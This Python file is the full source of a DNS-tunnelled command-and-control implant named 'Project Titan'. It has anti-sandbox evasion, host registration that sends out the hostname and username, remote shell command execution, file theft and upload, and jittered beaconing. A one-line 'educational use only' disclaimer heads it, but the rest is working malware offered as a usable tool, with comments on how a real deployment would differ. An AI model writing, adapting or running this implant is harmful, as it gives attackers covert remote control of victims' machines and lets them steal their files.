"""
Project Titan - APT-Grade C2 Agent (Implant/Beacon)
====================================================
A stealthy implant that communicates with the C2 server via DNS queries.
Features: Encrypted comms, Jitter (randomized sleep), Anti-Sandbox checks.

EDUCATIONAL USE ONLY - Unauthorized access to computer systems is illegal.
"""

import socket
import base64
import json
import os
import platform
import subprocess
import time
import random
import uuid
from cryptography.fernet import Fernet

# ==================== CONFIGURATION ====================
C2_DOMAIN = "titan.local"
DNS_SERVER = "127.0.0.1"  # In real scenario, this would be the attacker's DNS
DNS_PORT = 5353
AGENT_ID = str(uuid.uuid4())[:8]
ENCRYPTION_KEY = b''  # Will be set after registration (hardcoded in real implant)

# Jitter settings (anti-traffic-analysis)
BEACON_INTERVAL = 10  # Base seconds between beacons
JITTER_PERCENT = 30   # +/- 30% randomization

# ==================== ANTI-SANDBOX CHECKS ====================
def anti_sandbox():
    """Basic sandbox detection techniques"""
    checks_passed = 0
    
    # Check 1: Minimum RAM (sandboxes often have low RAM)
    try:
        import psutil
        if psutil.virtual_memory().total > 2 * 1024 * 1024 * 1024:  # > 2GB
            checks_passed += 1
    except:
        checks_passed += 1  # Module not available, skip check
    
    # Check 2: Check for common VM artifacts
    vm_artifacts = ["vmware", "virtualbox", "vbox", "qemu", "xen"]
    system_info = platform.platform().lower()
    if not any(vm in system_info for vm in vm_artifacts):
        checks_passed += 1
    
    # Check 3: Check process count (sandboxes have few processes)
    try:
        import psutil
        if len(psutil.pids()) > 50:
            checks_passed += 1
    except:
        checks_passed += 1
    
    # Check 4: User interaction check (mouse movement)
    # In real implant, would check for recent mouse/keyboard activity
    checks_passed += 1
    
    return checks_passed >= 3

# ==================== DNS COMMUNICATION ====================
def dns_query(subdomain):
    """
    Send a DNS query and extract response from TXT record.
    Subdomain format: {action}.{agent_id}.{data}.titan.local
    """
    try:
        import dns.resolver
        
        full_domain = f"{subdomain}.{C2_DOMAIN}"
        resolver = dns.resolver.Resolver()
        resolver.nameservers = [DNS_SERVER]
        resolver.port = DNS_PORT
        
        answers = resolver.resolve(full_domain, 'TXT')
        for rdata in answers:
            response = base64.b64decode(str(rdata).strip('"')).decode()
            return response
    except Exception as e:
        return None

def dns_query_raw(subdomain):
    """Raw socket DNS query (fallback, no external deps)"""
    import struct
    
    full_domain = f"{subdomain}.{C2_DOMAIN}"
    
    # Build DNS query packet
    transaction_id = random.randint(0, 65535)
    flags = 0x0100  # Standard query
    questions = 1
    
    header = struct.pack('>HHHHHH', transaction_id, flags, questions, 0, 0, 0)
    
    # Encode domain name
    qname = b''
    for part in full_domain.split('.'):
        qname += bytes([len(part)]) + part.encode()
    qname += b'\x00'
    
    qtype = 16  # TXT
    qclass = 1  # IN
    question = qname + struct.pack('>HH', qtype, qclass)
    
    packet = header + question
    
    try:
        sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        sock.settimeout(5)
        sock.sendto(packet, (DNS_SERVER, DNS_PORT))
        response, _ = sock.recvfrom(1024)
        sock.close()
        
        # Parse TXT record from response (simplified)
        # In production, use proper DNS parsing
        return response.decode('utf-8', errors='ignore')
    except:
        return None

# ==================== AGENT LOGIC ====================
def get_system_info():
    """Gather system information for registration"""
    return {
        "hostname": platform.node(),
        "os": f"{platform.system()} {platform.release()}",
        "arch": platform.machine(),
        "user": os.getenv("USERNAME", os.getenv("USER", "unknown"))
    }

def register():
    """Register with the C2 server"""
    info = get_system_info()
    encoded_info = base64.b64encode(json.dumps(info).encode()).decode()
    
    # Replace dots in base64 to avoid DNS issues
    encoded_info = encoded_info.replace("=", "-")
    
    response = dns_query(f"register.{AGENT_ID}.{encoded_info}")
    return response == "REGISTERED"

def beacon():
    """Check in with C2 for tasks"""
    response = dns_query(f"beacon.{AGENT_ID}")
    return response

def execute_task(task_data):
    """Execute a task from the C2 server"""
    try:
        task = json.loads(task_data)
        task_type = task.get("type")
        
        if task_type == "shell":
            command = task.get("command")
            try:
                result = subprocess.check_output(
                    command, 
                    shell=True, 
                    stderr=subprocess.STDOUT,
                    timeout=30
                )
                return {"status": "success", "output": result.decode()}
            except subprocess.CalledProcessError as e:
                return {"status": "error", "output": e.output.decode()}
            except subprocess.TimeoutExpired:
                return {"status": "timeout", "output": "Command timed out"}
        
        elif task_type == "download":
            # Download file from agent
            filepath = task.get("path")
            if os.path.exists(filepath):
                with open(filepath, 'rb') as f:
                    content = base64.b64encode(f.read()).decode()
                return {"status": "success", "output": content}
            return {"status": "error", "output": "File not found"}
        
        elif task_type == "upload":
            # Upload file to agent
            filepath = task.get("path")
            content = base64.b64decode(task.get("content"))
            with open(filepath, 'wb') as f:
                f.write(content)
            return {"status": "success", "output": f"Written to {filepath}"}
        
        elif task_type == "sleep":
            # Change beacon interval
            global BEACON_INTERVAL
            BEACON_INTERVAL = int(task.get("interval", 10))
            return {"status": "success", "output": f"Interval set to {BEACON_INTERVAL}s"}
        
        return {"status": "error", "output": "Unknown task type"}
        
    except Exception as e:
        return {"status": "error", "output": str(e)}

def send_result(result):
    """Send task result back to C2"""
    try:
        cipher = Fernet(ENCRYPTION_KEY)
        encrypted = cipher.encrypt(json.dumps(result).encode()).decode()
        response = dns_query(f"result.{AGENT_ID}.{encrypted}")
        return response == "ACK"
    except:
        return False

def calculate_sleep():
    """Calculate sleep time with jitter"""
    jitter = BEACON_INTERVAL * (JITTER_PERCENT / 100)
    return BEACON_INTERVAL + random.uniform(-jitter, jitter)

# ==================== MAIN LOOP ====================
def main():
    print(f"[*] Titan Agent Starting... ID: {AGENT_ID}")
    
    # Anti-Sandbox Check
    if not anti_sandbox():
        print("[-] Sandbox detected. Exiting.")
        return
    
    print("[+] Anti-sandbox checks passed.")
    
    # Registration
    print("[*] Attempting registration...")
    if register():
        print("[+] Registered with C2 server.")
    else:
        print("[-] Registration failed. Retrying...")
        time.sleep(10)
        return main()
    
    # Main beacon loop
    print("[*] Entering beacon loop...")
    while True:
        try:
            response = beacon()
            
            if response and response.startswith("TASK:"):
                encrypted_task = response[5:]
                cipher = Fernet(ENCRYPTION_KEY)
                task_data = cipher.decrypt(encrypted_task.encode()).decode()
                
                print(f"[+] Received task: {task_data[:50]}...")
                result = execute_task(task_data)
                send_result(result)
            
            sleep_time = calculate_sleep()
            time.sleep(sleep_time)
            
        except KeyboardInterrupt:
            print("\n[*] Agent terminated.")
            break
        except Exception as e:
            print(f"[-] Error: {e}")
            time.sleep(60)  # Longer sleep on error

if __name__ == "__main__":
    main()
